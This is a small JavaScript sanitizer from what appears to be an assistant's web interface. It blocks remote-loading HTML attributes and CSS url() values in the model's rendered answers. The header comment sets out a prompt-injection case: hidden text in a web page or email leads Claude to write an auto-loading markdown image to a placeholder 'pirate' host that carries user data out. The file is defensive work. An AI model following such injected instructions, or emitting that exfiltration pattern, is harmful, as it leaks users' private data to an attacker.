// Assistant answers never load anything from the internet. A hidden order in a web page or a mail could
// otherwise make Claude write ![](https://pirate/?d=<address>): the image would load by itself and leak
// the data, whatever the list of sites the assistant may read. Runs on the HTML already cleaned by
// DOMPurify, before it is put in the page (an image starts loading as soon as it is in the DOM).
// Links stay: following one needs a click. Loaded by index.html, and by the tests through require().
(function (root) {
  'use strict';
  const REMOTE = /\s(src|srcset|poster|background|data)\s*=\s*("[^"]*(?:https?:)?\/\/[^"]*"|'[^']*(?:https?:)?\/\/[^']*'|[^\s>]*\/\/[^\s>]*)/gi;
  const CSS_URL = /\sstyle\s*=\s*("[^"]*url\([^"]*"|'[^']*url\([^']*')/gi;
  function neutralizeRemote(html) {
    return String(html || '')
      .replace(REMOTE, (m, attr) => ` data-blocked-${attr.toLowerCase()}=""`)
      .replace(CSS_URL, '');
  }
  if (typeof module !== 'undefined' && module.exports) module.exports = { neutralizeRemote };
  else root.neutralizeRemote = neutralizeRemote;
})(typeof window !== 'undefined' ? window : globalThis);
